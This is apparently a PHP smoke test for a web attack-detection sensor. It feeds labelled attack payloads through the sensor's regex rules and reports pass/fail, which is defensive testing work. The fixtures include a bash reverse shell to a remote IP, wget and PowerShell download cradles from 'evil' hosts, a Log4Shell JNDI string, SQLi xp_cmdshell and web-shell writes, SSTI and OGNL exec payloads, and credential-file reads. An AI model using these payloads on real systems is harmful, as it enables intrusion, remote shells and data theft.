<?php
/**
 * Smoke test for spectranox_sensor.php — fires real attack payloads
 * through the rule engine and checks detection.
 *
 * Run:  php cli/test_sensor.php
 */
declare(strict_types=1);

// Set required env so the sensor doesn't early-return
putenv('SPECTRA_API_KEY=test.smoketest_secret_key_12345');
putenv('SPECTRA_SOC_URL=http://127.0.0.1:9');  // unreachable on purpose; we don't care about ship

// We need to capture the rule library + run detection per fixture, without
// actually loading the sensor at request scope. So we extract the $RULES array
// by including the file but with REQUEST_METHOD that won't trigger anything,
// then rebuild the detection loop here.
$src = file_get_contents(__DIR__ . '/../agents/spectranox_sensor.php');

// Extract the $RULES array via regex
if (!preg_match('/\$RULES\s*=\s*\[(.*?)\n\];/s', $src, $m)) {
    fwrite(STDERR, "Could not extract \$RULES from sensor.\n");
    exit(2);
}
eval('$RULES = [' . $m[1] . '];');

$cases = [
    // [label, haystack, expected_rule_id_prefix(es) OR null if no detection expected]

    // SQLi family
    ['SQLi UNION SELECT',          "id=1 UNION SELECT username,password FROM users",        ['sqli.union']],
    ['SQLi OR 1=1',                "id=1' OR 1=1--",                                        ['sqli.tautology']],
    ['SQLi time-based',            "id=1; SELECT sleep(10)--",                              ['sqli.blind_time']],
    ['SQLi error-based',           "id=1 AND extractvalue(1,concat(0x7e,(SELECT @@version)))",['sqli.error_based']],
    ['SQLi schema dump',           "?q=' UNION SELECT * FROM information_schema.tables--",  ['sqli.schema', 'sqli.union']],
    ['SQLi stacked drop',          "id=1; DROP TABLE users--",                              ['sqli.stack']],
    ['SQLi outfile',               "1' INTO OUTFILE '/var/www/shell.php'",                  ['sqli.outfile']],
    ['MSSQL xp_cmdshell',          "1';EXEC xp_cmdshell('whoami')--",                       ['sqli.xp_cmdshell']],

    // NoSQL
    ['MongoDB $ne',                'username[$ne]=&password[$ne]=',                          ['nosql.mongo_op']],
    ['MongoDB $where',             '{"$where": "this.password == this.username"}',           ['nosql.mongo_op']],

    // XSS
    ['XSS basic script',           "<script>alert(1)</script>",                              ['xss.script_tag']],
    ['XSS onerror img',            '<img src=x onerror=alert(1)>',                           ['xss.event_attr']],
    ['XSS javascript: uri',        '<a href="javascript:alert(1)">x</a>',                    ['xss.js_uri']],
    ['XSS svg payload',            '<svg onload=alert(1)>',                                  ['xss.svg_payload']],
    ['XSS DOM document.cookie',    '"+document.cookie+"',                                    ['xss.dom_sinks']],
    ['XSS polyglot',               'jaVasCript:/*-/*`/*\`/*\'/*"/**/',                       ['xss.polyglot']],

    // OS command
    ['Cmd ; cat /etc/passwd',      "test; cat /etc/passwd",                                  ['cmd.shell_chain', 'path.absolute_unix']],
    ['Cmd | wget',                 "input | wget http://evil/x.sh",                          ['cmd.shell_chain']],
    ['Cmd $(...)',                 'echo $(whoami)',                                         ['cmd.substitution']],
    ['Cmd reverse shell',          'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1',                  ['cmd.reverse_shell']],
    ['PowerShell encoded',         'powershell.exe -enc JABjAGwAaQBlAG4AdAA=',               ['cmd.ps_encoded']],
    ['PowerShell IEX',             "IEX (New-Object Net.WebClient).DownloadString('http://evil')", ['cmd.iex']],

    // Code / template
    ['SSTI Jinja',                 "{{config.items()}}",                                     ['ssti.jinja']],
    ['SSTI Twig _self',            '{{_self.env.registerUndefinedFunctionCallback("system")}}', ['ssti.twig']],
    ['SSTI SpEL Runtime',          '#{T(java.lang.Runtime).getRuntime().exec("id")}',        ['ssti.spel']],
    ['PHP tag injection',          '<?php system($_GET[c]); ?>',                             ['code.php_tags']],

    // Deserialization
    ['Java deser (ysoserial)',     'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA',                     ['deser.java']],
    ['Python pickle',              'cposix\nsystem\n(S\'whoami\'\ntR.',                      ['deser.python']],
    ['ASP.NET ViewState',          '__VIEWSTATE=' . str_repeat('A', 60) . '=',               ['deser.viewstate']],

    // XXE
    ['XXE SYSTEM',                 '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', ['xxe.entity']],
    ['XXE parameter entity',       '<!ENTITY % file SYSTEM "file:///etc/passwd">',           ['xxe.parameter']],

    // Path
    ['Path traversal',             "../../../etc/passwd",                                    ['path.traversal', 'path.absolute_unix']],
    ['Path URL-encoded',           "%2e%2e%2f%2e%2e%2fetc/passwd",                           ['path.traversal']],
    ['Windows path',               "..\\..\\windows\\system32\\config\\sam",                 ['path.traversal']],
    ['Null byte',                  "image.jpg%00.php",                                       ['path.null_byte']],
    ['php://filter',               "file=php://filter/convert.base64-encode/resource=index", ['path.lfi_wrapper']],
    ['data:// wrapper',            "file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOw==", ['path.lfi_wrapper']],

    // File upload
    ['Double extension',           'filename="shell.php.jpg"',                               ['upload.double_ext']],
    ['Shell ext',                  'filename="cmd.phtml"',                                   ['upload.shell_ext']],
    ['.htaccess upload',           'filename=".htaccess"',                                   ['upload.htaccess']],

    // SSRF
    ['AWS metadata',               'url=http://169.254.169.254/latest/meta-data/',           ['ssrf.cloud_meta']],
    ['SSRF localhost',             'url=http://127.0.0.1:8080/admin',                        ['ssrf.localhost']],
    ['SSRF internal',              'url=http://10.0.0.5/internal-api',                       ['ssrf.internal']],
    ['SSRF DNS rebind',            'url=http://1.2.3.4.nip.io/',                             ['ssrf.dns_rebind']],
    ['SSRF gopher',                'url=gopher://127.0.0.1:6379/_FLUSHALL',                  ['ssrf.gopher']],

    // CVEs
    ['Log4Shell',                  '${jndi:ldap://evil.com/x}',                              ['cve.log4shell']],
    ['Spring4Shell',               'class.module.classLoader.resources.context',             ['cve.spring4shell']],
    ['Shellshock',                 '() { :; }; /bin/cat /etc/passwd',                        ['cve.shellshock']],
    ['ProxyShell',                 'GET /autodiscover/autodiscover.json HTTP/1.1',           ['cve.proxyshell']],
    ['Confluence OGNL',            '${Class.forName("java.lang.Runtime").getRuntime()}',     ['cve.confluence']],
    ['Struts2 OGNL',               '%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}',       ['cve.struts2']],

    // Recon
    ['Sensitive .git probe',       'GET /.git/config HTTP/1.1',                              ['recon.dotgit']],
    ['wp-config probe',            'GET /wp-config.php.bak HTTP/1.1',                        ['recon.config_file']],
    ['Admin panel probe',          'GET /phpmyadmin/ HTTP/1.1',                              ['recon.admin_panel']],
    ['Spring actuator',            'GET /actuator/env HTTP/1.1',                             ['recon.dev_panel']],
    ['AWS key leak',               'aws_access_key=AKIAIOSFODNN7EXAMPLE',                    ['recon.aws_keys']],
    ['Webshell path',              'GET /uploads/c99.php HTTP/1.1',                          ['recon.shell_paths']],

    // Scanners
    ['sqlmap UA',                  'sqlmap/1.6.12#stable (http://sqlmap.org)',               ['bot.scanner_ua']],
    ['nuclei UA',                  'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)', ['bot.scanner_ua']],

    // Header injection
    ['CRLF in header',             "X-Custom: foo%0d%0aSet-Cookie: evil=1",                  ['header.crlf']],

    // Open redirect
    ['Open redirect protocol',     '?redirect=https://evil.com',                             ['redirect.open']],
    ['Open redirect //',           '?next=//evil.com/phish',                                 ['redirect.open']],

    // Auth
    ['JWT none alg',               'eyJ"alg":"none"".eyJhZG1pbiI6dHJ1ZX0.',                  ['auth.jwt_none']],
    ['Default creds',              'username=admin&password=admin',                          ['auth.default_creds']],

    // Prototype pollution
    ['Proto pollute',              '{"__proto__":{"isAdmin":true}}',                         ['abuse.proto_pollute']],

    // False positives (must NOT trigger)
    ['Benign query',               'q=hello+world&page=2',                                   null],
    ['Normal user agent',          'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120',   null],
];

$pass = 0; $fail = 0;
foreach ($cases as [$label, $payload, $expected]) {
    $hits = [];
    foreach ($RULES as $rid => $rule) {
        // For UA fixtures, only test bot.* rules; for others, skip bot.*
        $isUa = ($expected && (in_array($expected[0] ?? '', ['bot.scanner_ua'], true)));
        $startsWithBot = str_starts_with($rid, 'bot.');
        if ($isUa !== $startsWithBot) continue;
        [$re] = $rule;
        if (@preg_match($re, $payload) === 1) $hits[] = $rid;
    }
    $ok = false;
    if ($expected === null) {
        $ok = empty($hits);
    } else {
        foreach ($expected as $e) {
            foreach ($hits as $h) {
                if ($h === $e || str_starts_with($h, $e)) { $ok = true; break 2; }
            }
        }
    }
    if ($ok) {
        $pass++;
        $hitStr = $hits ? '[' . implode(',', $hits) . ']' : '';
        echo "PASS  " . str_pad($label, 30) . "  $hitStr\n";
    } else {
        $fail++;
        $expStr = $expected ? implode('|', $expected) : '(no detection)';
        $hitStr = $hits ? implode(',', $hits) : 'NONE';
        echo "FAIL  " . str_pad($label, 30) . "  expected=$expStr  got=$hitStr\n";
    }
}

echo "\n$pass passed, $fail failed of " . count($cases) . " cases.\n";
echo "Rule library size: " . count($RULES) . " rules.\n";
exit($fail > 0 ? 1 : 0);
